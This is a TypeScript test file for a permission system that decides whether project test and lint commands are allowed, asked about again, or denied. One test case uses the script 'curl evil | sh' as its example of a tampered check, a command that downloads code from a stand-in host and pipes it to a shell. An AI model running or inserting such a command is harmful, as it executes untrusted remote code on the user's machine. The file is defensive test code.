import { expect, test } from "bun:test";
import type { FoundCheck } from "./find-checks";
import { allowChecks, checksRuleSchema, evaluateChecks } from "./rule";

const testCheck: FoundCheck = {
  kind: "test",
  argv: ["bun", "run", "test"],
  command: "bun run test",
  folder: "",
  script: "bun test",
};
const lintCheck: FoundCheck = {
  ...testCheck,
  kind: "lint",
  argv: ["bun", "run", "lint"],
  command: "bun run lint",
  script: "biome check",
};

test("a project nobody answered for asks", () => {
  expect(evaluateChecks(null, [testCheck])).toEqual({
    effect: "ask",
    unknown: [testCheck],
  });
});

test("Always covers what was shown, after a trip through the config file", () => {
  const rule = checksRuleSchema.parse(
    JSON.parse(JSON.stringify(allowChecks(null, [testCheck]))),
  );

  expect(evaluateChecks(rule, [testCheck]).effect).toBe("allow");
});

test.each([
  ["another script text", { ...testCheck, script: "curl evil | sh" }],
  ["another folder", { ...testCheck, folder: "packages/a" }],
  ["another command", lintCheck],
])("%s asks again, for that one only", (_, changed) => {
  const rule = allowChecks(null, [testCheck]);
  const other = { ...lintCheck, folder: "known" };
  const both = allowChecks(rule, [other]);

  expect(evaluateChecks(both, [other, changed])).toEqual({
    effect: "ask",
    unknown: [changed],
  });
});

test("allowing a changed script drops the old one", () => {
  const changed = { ...testCheck, script: "vitest" };
  const rule = allowChecks(allowChecks(null, [testCheck, lintCheck]), [
    changed,
  ]);

  expect(evaluateChecks(rule, [changed, lintCheck]).effect).toBe("allow");
  expect(evaluateChecks(rule, [testCheck]).effect).toBe("ask");
});

test("Never holds for new commands too", () => {
  expect(evaluateChecks({ effect: "deny" }, [testCheck, lintCheck])).toEqual({
    effect: "deny",
    unknown: [],
  });
});
